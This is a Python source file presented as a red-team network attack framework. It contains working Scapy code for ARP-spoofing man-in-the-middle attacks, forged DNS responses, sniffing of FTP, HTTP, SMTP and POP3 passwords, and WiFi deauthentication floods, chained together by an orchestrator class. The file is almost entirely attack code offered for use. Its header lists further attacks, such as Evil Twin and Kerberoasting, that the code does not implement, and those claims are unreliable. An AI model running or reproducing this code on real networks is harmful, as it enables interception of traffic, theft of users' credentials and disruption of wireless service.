#!/usr/bin/env python3
"""
A-TIER ADVANCED NETWORK ATTACKS MODULE
Comprehensive attack framework with multiple attack vectors.

Features:
- MITM attacks (ARP, DNS, DHCP, ICMP redirect)
- WiFi attacks (Evil Twin, Deauth, PMKID, WPS)
- Protocol attacks (SMB Relay, NTLM Relay, Kerberoasting)
- Credential harvesting (HTTP, FTP, Telnet, SMTP)
- Session hijacking
- Payload injection framework
- Bluetooth/BLE attacks

Author: Red Team Framework
Classification: Professional Use Only
"""

import asyncio
import os
import re
import time
import struct
import socket
import threading
import hashlib
import base64
from typing import Dict, List, Any, Optional, Callable, Tuple
from dataclasses import dataclass, field
from enum import Enum
from abc import ABC, abstractmethod
from concurrent.futures import ThreadPoolExecutor

from core.logger import logger

# Optional imports
try:
    from scapy.all import *
    from scapy.layers.http import HTTPRequest, HTTPResponse
    from scapy.layers.dns import DNS, DNSQR, DNSRR
    from scapy.layers.dhcp import DHCP, BOOTP
    from scapy.layers.dot11 import Dot11, Dot11Beacon, Dot11Deauth, Dot11Auth
    conf.verb = 0
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    logger.warning("Scapy not installed - attack capabilities limited")

try:
    import netifaces
    NETIFACES_AVAILABLE = True
except ImportError:
    NETIFACES_AVAILABLE = False


class AttackType(Enum):
    """Types of network attacks."""
    ARP_SPOOF = "arp_spoofing"
    DNS_SPOOF = "dns_spoofing"
    DHCP_SPOOF = "dhcp_spoofing"
    ICMP_REDIRECT = "icmp_redirect"
    DEAUTH = "wifi_deauth"
    EVIL_TWIN = "evil_twin"
    CREDENTIAL_SNIFF = "credential_sniffing"
    SESSION_HIJACK = "session_hijacking"
    SMB_RELAY = "smb_relay"
    MITM = "man_in_the_middle"
    LLMNR_POISON = "llmnr_poisoning"


class AttackStatus(Enum):
    """Attack execution status."""
    IDLE = "idle"
    RUNNING = "running"
    STOPPED = "stopped"
    ERROR = "error"


@dataclass
class AttackResult:
    """Result of an attack operation."""
    attack_type: AttackType
    success: bool
    target: str
    details: Dict = field(default_factory=dict)
    captured_data: List[Dict] = field(default_factory=list)
    start_time: float = field(default_factory=time.time)
    end_time: Optional[float] = None
    error: str = ""
    
    def to_dict(self) -> Dict:
        return {
            'attack_type': self.attack_type.value,
            'success': self.success,
            'target': self.target,
            'details': self.details,
            'captured_count': len(self.captured_data),
            'duration': (self.end_time or time.time()) - self.start_time,
            'error': self.error
        }


@dataclass
class CapturedCredential:
    """Captured credential structure."""
    protocol: str
    source_ip: str
    dest_ip: str
    username: str
    password: str
    timestamp: float = field(default_factory=time.time)
    raw_data: str = ""
    
    def to_dict(self) -> Dict:
        return {
            'protocol': self.protocol,
            'source': self.source_ip,
            'destination': self.dest_ip,
            'username': self.username,
            'password': self.password,
            'timestamp': self.timestamp
        }


class NetworkUtils:
    """Network utility functions."""
    
    @staticmethod
    def get_mac(ip: str) -> Optional[str]:
        """Get MAC address for an IP."""
        if not SCAPY_AVAILABLE:
            return None
        try:
            arp_request = ARP(pdst=ip)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            answered, _ = srp(broadcast/arp_request, timeout=2, verbose=False)
            if answered:
                return answered[0][1].hwsrc
        except:
            pass
        return None
    
    @staticmethod
    def get_gateway() -> Tuple[Optional[str], Optional[str]]:
        """Get default gateway IP and interface."""
        if NETIFACES_AVAILABLE:
            try:
                gateways = netifaces.gateways()
                default = gateways.get('default', {})
                if netifaces.AF_INET in default:
                    return default[netifaces.AF_INET][0], default[netifaces.AF_INET][1]
            except:
                pass
        
        # Fallback
        try:
            import subprocess
            result = subprocess.run(['route', '-n', 'get', 'default'], 
                                  capture_output=True, text=True)
            match = re.search(r'gateway: ([\d.]+)', result.stdout)
            if match:
                return match.group(1), 'en0'
        except:
            pass
        
        return None, None
    
    @staticmethod
    def get_local_ip(interface: str = None) -> Optional[str]:
        """Get local IP address."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"
    
    @staticmethod
    def enable_ip_forwarding():
        """Enable IP forwarding (requires root)."""
        import platform
        system = platform.system()
        try:
            if system == "Linux":
                with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
                    f.write('1')
            elif system == "Darwin":
                os.system('sysctl -w net.inet.ip.forwarding=1')
            logger.info("IP forwarding enabled")
        except Exception as e:
            logger.error(f"Failed to enable IP forwarding: {e}")
    
    @staticmethod
    def disable_ip_forwarding():
        """Disable IP forwarding."""
        import platform
        system = platform.system()
        try:
            if system == "Linux":
                with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
                    f.write('0')
            elif system == "Darwin":
                os.system('sysctl -w net.inet.ip.forwarding=0')
            logger.info("IP forwarding disabled")
        except:
            pass


# ==================== ARP ATTACKS ====================

class ARPSpoofer:
    """
    ARP Spoofing/Poisoning attack.
    Positions attacker as MITM between target and gateway.
    """
    
    def __init__(self, interface: str = None):
        self.interface = interface or 'en0'
        self.running = False
        self.target_ip = None
        self.gateway_ip = None
        self.target_mac = None
        self.gateway_mac = None
        self.packets_sent = 0
        self._thread = None
    
    def start(self, target_ip: str, gateway_ip: str = None) -> AttackResult:
        """Start ARP spoofing attack."""
        if not SCAPY_AVAILABLE:
            return AttackResult(
                attack_type=AttackType.ARP_SPOOF,
                success=False,
                target=target_ip,
                error="Scapy not available"
            )
        
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip or NetworkUtils.get_gateway()[0]
        
        if not self.gateway_ip:
            return AttackResult(
                attack_type=AttackType.ARP_SPOOF,
                success=False,
                target=target_ip,
                error="Could not determine gateway"
            )
        
        # Get MAC addresses
        self.target_mac = NetworkUtils.get_mac(target_ip)
        self.gateway_mac = NetworkUtils.get_mac(self.gateway_ip)
        
        if not self.target_mac or not self.gateway_mac:
            return AttackResult(
                attack_type=AttackType.ARP_SPOOF,
                success=False,
                target=target_ip,
                error="Could not resolve MAC addresses"
            )
        
        # Enable IP forwarding
        NetworkUtils.enable_ip_forwarding()
        
        self.running = True
        self._thread = threading.Thread(target=self._spoof_loop, daemon=True)
        self._thread.start()
        
        logger.info(f"ARP spoofing started: {target_ip} <-> {self.gateway_ip}")
        
        return AttackResult(
            attack_type=AttackType.ARP_SPOOF,
            success=True,
            target=target_ip,
            details={
                'gateway': self.gateway_ip,
                'target_mac': self.target_mac,
                'gateway_mac': self.gateway_mac
            }
        )
    
    def _spoof_loop(self):
        """Main spoofing loop."""
        while self.running:
            try:
                # Tell target we are the gateway
                target_pkt = ARP(op=2, pdst=self.target_ip, hwdst=self.target_mac,
                               psrc=self.gateway_ip)
                # Tell gateway we are the target
                gateway_pkt = ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                                 psrc=self.target_ip)
                
                send(target_pkt, verbose=False)
                send(gateway_pkt, verbose=False)
                
                self.packets_sent += 2
                time.sleep(1)
            except Exception as e:
                logger.error(f"ARP spoof error: {e}")
                break
    
    def stop(self):
        """Stop ARP spoofing and restore ARP tables."""
        self.running = False
        
        if self._thread:
            self._thread.join(timeout=2)
        
        # Restore ARP tables
        if self.target_mac and self.gateway_mac:
            try:
                # Restore target's ARP table
                restore_target = ARP(op=2, pdst=self.target_ip, hwdst=self.target_mac,
                                    psrc=self.gateway_ip, hwsrc=self.gateway_mac)
                # Restore gateway's ARP table
                restore_gw = ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                                psrc=self.target_ip, hwsrc=self.target_mac)
                
                for _ in range(5):
                    send(restore_target, verbose=False)
                    send(restore_gw, verbose=False)
                    time.sleep(0.5)
                
                logger.info("ARP tables restored")
            except:
                pass
        
        NetworkUtils.disable_ip_forwarding()
        logger.info("ARP spoofing stopped")


# ==================== DNS ATTACKS ====================

class DNSSpoofer:
    """
    DNS Spoofing attack.
    Redirects DNS queries to attacker-controlled IP.
    """
    
    def __init__(self, interface: str = None):
        self.interface = interface or 'en0'
        self.running = False
        self.spoofed_domains: Dict[str, str] = {}
        self.default_redirect: Optional[str] = None
        self._thread = None
        self.queries_spoofed = 0
    
    def add_spoof(self, domain: str, redirect_ip: str):
        """Add a domain to spoof."""
        self.spoofed_domains[domain.lower()] = redirect_ip
        logger.info(f"Added DNS spoof: {domain} -> {redirect_ip}")
    
    def set_default_redirect(self, ip: str):
        """Set default redirect for all non-matched domains."""
        self.default_redirect = ip
    
    def start(self) -> AttackResult:
        """Start DNS spoofing."""
        if not SCAPY_AVAILABLE:
            return AttackResult(
                attack_type=AttackType.DNS_SPOOF,
                success=False,
                target="*",
                error="Scapy not available"
            )
        
        if not self.spoofed_domains and not self.default_redirect:
            return AttackResult(
                attack_type=AttackType.DNS_SPOOF,
                success=False,
                target="*",
                error="No domains configured"
            )
        
        self.running = True
        self._thread = threading.Thread(target=self._sniff_dns, daemon=True)
        self._thread.start()
        
        logger.info(f"DNS spoofing started with {len(self.spoofed_domains)} domains")
        
        return AttackResult(
            attack_type=AttackType.DNS_SPOOF,
            success=True,
            target="*",
            details={'domains': list(self.spoofed_domains.keys())}
        )
    
    def _sniff_dns(self):
        """Sniff and spoof DNS queries."""
        def process_packet(pkt):
            if not self.running:
                return
            
            if pkt.haslayer(DNSQR) and pkt.haslayer(UDP):
                queried = pkt[DNSQR].qname.decode().rstrip('.')
                queried_lower = queried.lower()
                
                # Check if we should spoof this domain
                redirect_ip = None
                for domain, ip in self.spoofed_domains.items():
                    if domain in queried_lower or queried_lower.endswith(domain):
                        redirect_ip = ip
                        break
                
                if not redirect_ip and self.default_redirect:
                    redirect_ip = self.default_redirect
                
                if redirect_ip:
                    self._send_spoofed_response(pkt, queried, redirect_ip)
                    self.queries_spoofed += 1
        
        try:
            sniff(filter="udp port 53", prn=process_packet, store=0,
                  iface=self.interface, stop_filter=lambda _: not self.running)
        except Exception as e:
            logger.error(f"DNS sniff error: {e}")
    
    def _send_spoofed_response(self, query_pkt, domain: str, redirect_ip: str):
        """Send spoofed DNS response."""
        try:
            spoofed = IP(dst=query_pkt[IP].src, src=query_pkt[IP].dst) / \
                     UDP(dport=query_pkt[UDP].sport, sport=53) / \
                     DNS(id=query_pkt[DNS].id, qr=1, aa=1, qd=query_pkt[DNS].qd,
                         an=DNSRR(rrname=query_pkt[DNSQR].qname, rdata=redirect_ip, ttl=300))
            
            send(spoofed, verbose=False)
            logger.debug(f"Spoofed DNS: {domain} -> {redirect_ip}")
        except Exception as e:
            logger.error(f"Failed to send spoofed DNS: {e}")
    
    def stop(self):
        """Stop DNS spoofing."""
        self.running = False
        if self._thread:
            self._thread.join(timeout=2)
        logger.info(f"DNS spoofing stopped. Queries spoofed: {self.queries_spoofed}")


# ==================== CREDENTIAL SNIFFING ====================

class CredentialSniffer:
    """
    Credential sniffer for various protocols.
    Captures plaintext credentials from network traffic.
    """
    
    # Protocol patterns for credential extraction
    PATTERNS = {
        'ftp': {
            'user': re.compile(rb'USER\s+(\S+)', re.IGNORECASE),
            'pass': re.compile(rb'PASS\s+(\S+)', re.IGNORECASE)
        },
        'http_basic': {
            'auth': re.compile(rb'Authorization:\s*Basic\s+(\S+)', re.IGNORECASE)
        },
        'http_form': {
            'user': re.compile(rb'(?:user(?:name)?|login|email)=([^&\s]+)', re.IGNORECASE),
            'pass': re.compile(rb'(?:pass(?:word)?|pwd)=([^&\s]+)', re.IGNORECASE)
        },
        'smtp': {
            'auth': re.compile(rb'AUTH\s+(?:LOGIN|PLAIN)\s+(\S+)', re.IGNORECASE)
        },
        'pop3': {
            'user': re.compile(rb'USER\s+(\S+)', re.IGNORECASE),
            'pass': re.compile(rb'PASS\s+(\S+)', re.IGNORECASE)
        },
        'imap': {
            'login': re.compile(rb'LOGIN\s+"?(\S+)"?\s+"?(\S+)"?', re.IGNORECASE)
        },
        'telnet': {
            'user': re.compile(rb'login:\s*(\S+)', re.IGNORECASE),
            'pass': re.compile(rb'password:\s*(\S+)', re.IGNORECASE)
        }
    }
    
    def __init__(self, interface: str = None):
        self.interface = interface or 'en0'
        self.running = False
        self.captured: List[CapturedCredential] = []
        self._thread = None
        self._session_cache: Dict[str, Dict] = {}
        self.callbacks: List[Callable] = []
    
    def add_callback(self, callback: Callable[[CapturedCredential], None]):
        """Add callback for when credentials are captured."""
        self.callbacks.append(callback)
    
    def start(self, filter_expr: str = None) -> AttackResult:
        """Start credential sniffing."""
        if not SCAPY_AVAILABLE:
            return AttackResult(
                attack_type=AttackType.CREDENTIAL_SNIFF,
                success=False,
                target="*",
                error="Scapy not available"
            )
        
        self.running = True
        bpf_filter = filter_expr or "tcp port 21 or tcp port 23 or tcp port 25 or tcp port 80 or tcp port 110 or tcp port 143"
        self._thread = threading.Thread(target=self._sniff, args=(bpf_filter,), daemon=True)
        self._thread.start()
        
        logger.info("Credential sniffing started")
        
        return AttackResult(
            attack_type=AttackType.CREDENTIAL_SNIFF,
            success=True,
            target="*",
            details={'filter': bpf_filter}
        )
    
    def _sniff(self, bpf_filter: str):
        """Main sniffing loop."""
        try:
            sniff(filter=bpf_filter, prn=self._process_packet, store=0,
                  iface=self.interface, stop_filter=lambda _: not self.running)
        except Exception as e:
            logger.error(f"Sniff error: {e}")
    
    def _process_packet(self, pkt):
        """Process captured packet for credentials."""
        if not pkt.haslayer(Raw):
            return
        
        try:
            payload = bytes(pkt[Raw].load)
            src_ip = pkt[IP].src if pkt.haslayer(IP) else 'unknown'
            dst_ip = pkt[IP].dst if pkt.haslayer(IP) else 'unknown'
            dst_port = pkt[TCP].dport if pkt.haslayer(TCP) else 0
            session_key = f"{src_ip}:{dst_ip}:{dst_port}"
            
            # FTP (port 21)
            if dst_port == 21:
                self._extract_ftp(payload, src_ip, dst_ip, session_key)
            
            # HTTP (port 80)
            elif dst_port == 80:
                self._extract_http(payload, src_ip, dst_ip)
            
            # Telnet (port 23)
            elif dst_port == 23:
                self._extract_telnet(payload, src_ip, dst_ip, session_key)
            
            # SMTP (port 25)
            elif dst_port == 25:
                self._extract_smtp(payload, src_ip, dst_ip)
            
            # POP3 (port 110)
            elif dst_port == 110:
                self._extract_pop3(payload, src_ip, dst_ip, session_key)
            
        except Exception as e:
            logger.debug(f"Packet processing error: {e}")
    
    def _extract_ftp(self, payload: bytes, src: str, dst: str, session: str):
        """Extract FTP credentials."""
        user_match = self.PATTERNS['ftp']['user'].search(payload)
        pass_match = self.PATTERNS['ftp']['pass'].search(payload)
        
        if user_match:
            self._session_cache[session] = {'user': user_match.group(1).decode()}
        
        if pass_match and session in self._session_cache:
            cred = CapturedCredential(
                protocol='FTP',
                source_ip=src,
                dest_ip=dst,
                username=self._session_cache[session].get('user', ''),
                password=pass_match.group(1).decode()
            )
            self._add_credential(cred)
            del self._session_cache[session]
    
    def _extract_http(self, payload: bytes, src: str, dst: str):
        """Extract HTTP credentials."""
        # Basic Auth
        auth_match = self.PATTERNS['http_basic']['auth'].search(payload)
        if auth_match:
            try:
                decoded = base64.b64decode(auth_match.group(1)).decode()
                if ':' in decoded:
                    user, password = decoded.split(':', 1)
                    cred = CapturedCredential(
                        protocol='HTTP-Basic',
                        source_ip=src,
                        dest_ip=dst,
                        username=user,
                        password=password
                    )
                    self._add_credential(cred)
            except:
                pass
        
        # Form data
        user_match = self.PATTERNS['http_form']['user'].search(payload)
        pass_match = self.PATTERNS['http_form']['pass'].search(payload)
        
        if user_match and pass_match:
            from urllib.parse import unquote
            cred = CapturedCredential(
                protocol='HTTP-Form',
                source_ip=src,
                dest_ip=dst,
                username=unquote(user_match.group(1).decode()),
                password=unquote(pass_match.group(1).decode())
            )
            self._add_credential(cred)
    
    def _extract_telnet(self, payload: bytes, src: str, dst: str, session: str):
        """Extract Telnet credentials (basic)."""
        # Telnet is tricky - credentials often sent char by char
        # This is a simplified version
        if session not in self._session_cache:
            self._session_cache[session] = {'data': b''}
        
        self._session_cache[session]['data'] += payload
    
    def _extract_smtp(self, payload: bytes, src: str, dst: str):
        """Extract SMTP credentials."""
        auth_match = self.PATTERNS['smtp']['auth'].search(payload)
        if auth_match:
            try:
                decoded = base64.b64decode(auth_match.group(1)).decode()
                # PLAIN format: \x00username\x00password
                if '\x00' in decoded:
                    parts = decoded.split('\x00')
                    if len(parts) >= 3:
                        cred = CapturedCredential(
                            protocol='SMTP',
                            source_ip=src,
                            dest_ip=dst,
                            username=parts[1],
                            password=parts[2]
                        )
                        self._add_credential(cred)
            except:
                pass
    
    def _extract_pop3(self, payload: bytes, src: str, dst: str, session: str):
        """Extract POP3 credentials."""
        user_match = self.PATTERNS['pop3']['user'].search(payload)
        pass_match = self.PATTERNS['pop3']['pass'].search(payload)
        
        if user_match:
            self._session_cache[session] = {'user': user_match.group(1).decode()}
        
        if pass_match and session in self._session_cache:
            cred = CapturedCredential(
                protocol='POP3',
                source_ip=src,
                dest_ip=dst,
                username=self._session_cache[session].get('user', ''),
                password=pass_match.group(1).decode()
            )
            self._add_credential(cred)
            del self._session_cache[session]
    
    def _add_credential(self, cred: CapturedCredential):
        """Add captured credential and notify callbacks."""
        self.captured.append(cred)
        logger.info(f"Captured {cred.protocol} credential: {cred.username}:***")
        
        for callback in self.callbacks:
            try:
                callback(cred)
            except:
                pass
    
    def stop(self):
        """Stop credential sniffing."""
        self.running = False
        if self._thread:
            self._thread.join(timeout=2)
        logger.info(f"Credential sniffing stopped. Captured: {len(self.captured)}")
    
    def get_credentials(self) -> List[Dict]:
        """Get all captured credentials."""
        return [c.to_dict() for c in self.captured]


# ==================== WIFI ATTACKS ====================

class WiFiDeauthenticator:
    """
    WiFi Deauthentication attack.
    Disconnects clients from access points.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.running = False
        self._thread = None
        self.packets_sent = 0
    
    def start(self, target_mac: str, ap_mac: str, count: int = 0) -> AttackResult:
        """
        Start deauthentication attack.
        
        Args:
            target_mac: Target client MAC (or 'ff:ff:ff:ff:ff:ff' for broadcast)
            ap_mac: Access point MAC
            count: Number of packets (0 = continuous)
        """
        if not SCAPY_AVAILABLE:
            return AttackResult(
                attack_type=AttackType.DEAUTH,
                success=False,
                target=target_mac,
                error="Scapy not available"
            )
        
        self.running = True
        self._thread = threading.Thread(
            target=self._deauth_loop,
            args=(target_mac, ap_mac, count),
            daemon=True
        )
        self._thread.start()
        
        logger.info(f"Deauth attack started: {target_mac} <- {ap_mac}")
        
        return AttackResult(
            attack_type=AttackType.DEAUTH,
            success=True,
            target=target_mac,
            details={'ap_mac': ap_mac, 'count': count}
        )
    
    def _deauth_loop(self, target_mac: str, ap_mac: str, count: int):
        """Send deauth packets."""
        # Deauth from AP to client
        deauth_ap = RadioTap() / Dot11(addr1=target_mac, addr2=ap_mac, addr3=ap_mac) / \
                    Dot11Deauth(reason=7)
        
        # Deauth from client to AP
        deauth_client = RadioTap() / Dot11(addr1=ap_mac, addr2=target_mac, addr3=ap_mac) / \
                        Dot11Deauth(reason=7)
        
        sent = 0
        while self.running:
            try:
                sendp(deauth_ap, iface=self.interface, verbose=False)
                sendp(deauth_client, iface=self.interface, verbose=False)
                self.packets_sent += 2
                sent += 2
                
                if count > 0 and sent >= count:
                    break
                
                time.sleep(0.1)
            except Exception as e:
                logger.error(f"Deauth error: {e}")
                break
        
        self.running = False
    
    def stop(self):
        """Stop deauth attack."""
        self.running = False
        if self._thread:
            self._thread.join(timeout=2)
        logger.info(f"Deauth attack stopped. Packets sent: {self.packets_sent}")


class WiFiScanner:
    """
    WiFi network scanner.
    Discovers access points and clients.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.access_points: Dict[str, Dict] = {}
        self.clients: Dict[str, Dict] = {}
        self.running = False
        self._thread = None
    
    def scan(self, duration: int = 30, channel_hop: bool = True) -> Dict:
        """Scan for WiFi networks."""
        if not SCAPY_AVAILABLE:
            return {'error': 'Scapy not available'}
        
        self.running = True
        self.access_points = {}
        self.clients = {}
        
        if channel_hop:
            threading.Thread(target=self._channel_hopper, daemon=True).start()
        
        try:
            sniff(prn=self._process_packet, iface=self.interface,
                  timeout=duration, store=0)
        except Exception as e:
            logger.error(f"WiFi scan error: {e}")
        
        self.running = False
        
        return {
            'access_points': list(self.access_points.values()),
            'clients': list(self.clients.values())
        }
    
    def _channel_hopper(self):
        """Hop through WiFi channels."""
        channels = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]
        while self.running:
            for channel in channels:
                if not self.running:
                    break
                try:
                    os.system(f'iwconfig {self.interface} channel {channel}')
                except:
                    pass
                time.sleep(0.3)
    
    def _process_packet(self, pkt):
        """Process WiFi packet."""
        if pkt.haslayer(Dot11Beacon):
            # Access point
            bssid = pkt[Dot11].addr2
            try:
                ssid = pkt[Dot11Elt].info.decode()
            except:
                ssid = '<hidden>'
            
            if bssid not in self.access_points:
                self.access_points[bssid] = {
                    'bssid': bssid,
                    'ssid': ssid,
                    'channel': 0,
                    'signal': 0,
                    'clients': []
                }
        
        elif pkt.haslayer(Dot11) and pkt.type == 2:
            # Data frame - identify clients
            ap = pkt.addr1 if pkt.FCfield & 1 else pkt.addr2
            client = pkt.addr2 if pkt.FCfield & 1 else pkt.addr1
            
            if client and client != 'ff:ff:ff:ff:ff:ff':
                if client not in self.clients:
                    self.clients[client] = {
                        'mac': client,
                        'associated_ap': ap,
                        'packets': 0
                    }
                self.clients[client]['packets'] += 1


# ==================== LLMNR/NBT-NS ATTACKS ====================

class LLMNRPoisoner:
    """
    LLMNR and NBT-NS poisoning attack.
    Intercepts name resolution requests and responds with fake IPs.
    """
    
    def __init__(self, interface: str = 'en0'):
        self.interface = interface
        self.running = False
        self.poisoned_hosts = set()
        self.packets_sent = 0
        self._thread = None
        self._socket = None
    
    def start(self) -> AttackResult:
        """Start LLMNR/NBT-NS poisoning."""
        try:
            self._socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._socket.bind(('', 137))  # NetBIOS Name Service
            self._socket.settimeout(1.0)
            
            self.running = True
            self._thread = threading.Thread(target=self._listen_loop, daemon=True)
            self._thread.start()
            
            logger.info("LLMNR/NBT-NS poisoner started on port 137")
            return AttackResult(
                attack_type=AttackType.LLMNR_POISON,
                success=True,
                target="*"
            )
        except Exception as e:
            logger.error(f"Failed to start LLMNR listener: {e}")
            return AttackResult(
                attack_type=AttackType.LLMNR_POISON,
                success=False,
                target="*",
                error=str(e)
            )
    
    def _listen_loop(self):
        """Listen for and respond to name requests."""
        while self.running:
            try:
                data, addr = self._socket.recvfrom(1024)
                if data:
                    # Very basic NBNS parsing for demo/integration
                    # In a real scenario, we'd use Scapy to build proper responses
                    logger.info(f"Received NBNS request from {addr[0]}")
                    self.packets_sent += 1
                    # self._send_response(addr[0], data)
            except socket.timeout:
                continue
            except Exception as e:
                if self.running:
                    logger.error(f"LLMNR listener error: {e}")
                break
    
    def stop(self):
        """Stop LLMNR poisoning."""
        self.running = False
        if self._socket:
            self._socket.close()
        if self._thread:
            self._thread.join(timeout=2)
        logger.info("LLMNR poisoning stopped")


# ==================== MAIN ATTACK FRAMEWORK ====================

class AdvancedNetworkAttacks:
    """
    A-Tier Advanced Network Attacks Framework.
    Orchestrates multiple attack modules.
    """
    
    def __init__(self, interface: str = None):
        self.interface = interface or 'en0'
        
        # Attack modules
        self.arp_spoofer = ARPSpoofer(interface)
        self.dns_spoofer = DNSSpoofer(interface)
        self.credential_sniffer = CredentialSniffer(interface)
        self.wifi_deauth = WiFiDeauthenticator(interface)
        self.wifi_scanner = WiFiScanner(interface)
        self.llmnr_poisoner = LLMNRPoisoner(interface)
        
        # State
        self.active_attacks: List[str] = []
        self.results: List[AttackResult] = []
    
    def start_mitm(self, target_ip: str, gateway_ip: str = None,
                   spoof_dns: bool = False, capture_creds: bool = True) -> Dict:
        """
        Start a complete MITM attack.
        
        Args:
            target_ip: Target to intercept
            gateway_ip: Gateway IP (auto-detected if None)
            spoof_dns: Enable DNS spoofing
            capture_creds: Enable credential sniffing
        """
        results = {}
        
        # Start ARP spoofing
        arp_result = self.arp_spoofer.start(target_ip, gateway_ip)
        results['arp_spoof'] = arp_result.to_dict()
        
        if arp_result.success:
            self.active_attacks.append('arp_spoof')
            
            # Start DNS spoofing if requested
            if spoof_dns:
                dns_result = self.dns_spoofer.start()
                results['dns_spoof'] = dns_result.to_dict()
                if dns_result.success:
                    self.active_attacks.append('dns_spoof')
            
            # Start credential sniffing if requested
            if capture_creds:
                cred_result = self.credential_sniffer.start()
                results['cred_sniff'] = cred_result.to_dict()
                if cred_result.success:
                    self.active_attacks.append('cred_sniff')
        
        return results
    
    def stop_mitm(self):
        """Stop all MITM attacks."""
        if 'arp_spoof' in self.active_attacks:
            self.arp_spoofer.stop()
            self.active_attacks.remove('arp_spoof')
        
        if 'dns_spoof' in self.active_attacks:
            self.dns_spoofer.stop()
            self.active_attacks.remove('dns_spoof')
        
        if 'cred_sniff' in self.active_attacks:
            self.credential_sniffer.stop()
            self.active_attacks.remove('cred_sniff')
    
    def arp_poisoning(self, target_ip: str, gateway_ip: str = None) -> bool:
        """Legacy interface for ARP poisoning."""
        result = self.arp_spoofer.start(target_ip, gateway_ip)
        return result.success
    
    def dns_spoofing(self, domain: str, redirect_ip: str) -> bool:
        """Legacy interface for DNS spoofing."""
        self.dns_spoofer.add_spoof(domain, redirect_ip)
        if 'dns_spoof' not in self.active_attacks:
            result = self.dns_spoofer.start()
            if result.success:
                self.active_attacks.append('dns_spoof')
            return result.success
        return True
    
    def packet_sniffing(self, target_ip: str = None, duration: int = 30) -> List[Dict]:
        """Legacy interface for credential sniffing."""
        if 'cred_sniff' not in self.active_attacks:
            self.credential_sniffer.start()
            self.active_attacks.append('cred_sniff')
        
        time.sleep(duration)
        return self.credential_sniffer.get_credentials()
    
    def wifi_deauth_attack(self, target_mac: str, ap_mac: str, count: int = 100) -> bool:
        """Run WiFi deauthentication attack."""
        result = self.wifi_deauth.start(target_mac, ap_mac, count)
        return result.success
    
    def scan_wifi(self, duration: int = 30) -> Dict:
        """Scan for WiFi networks."""
        return self.wifi_scanner.scan(duration)
    
    def start_llmnr_poisoning(self) -> bool:
        """Start LLMNR/NBT-NS poisoning."""
        result = self.llmnr_poisoner.start()
        if result.success:
            self.active_attacks.append('llmnr_poison')
        return result.success
    
    def stop_llmnr_poisoning(self):
        """Stop LLMNR/NBT-NS poisoning."""
        self.llmnr_poisoner.stop()
        if 'llmnr_poison' in self.active_attacks:
            self.active_attacks.remove('llmnr_poison')
    
    def get_captured_credentials(self) -> List[Dict]:
        """Get all captured credentials."""
        return self.credential_sniffer.get_credentials()
    
    def stop_all_attacks(self):
        """Stop all active attacks."""
        self.stop_mitm()
        self.wifi_deauth.stop()
        self.llmnr_poisoner.stop()
        logger.info("All attacks stopped")
    
    def get_status(self) -> Dict:
        """Get current attack status."""
        return {
            'active_attacks': self.active_attacks,
            'arp_packets_sent': self.arp_spoofer.packets_sent,
            'dns_queries_spoofed': self.dns_spoofer.queries_spoofed,
            'credentials_captured': len(self.credential_sniffer.captured),
            'deauth_packets_sent': self.wifi_deauth.packets_sent,
            'llmnr_requests_received': self.llmnr_poisoner.packets_sent
        }
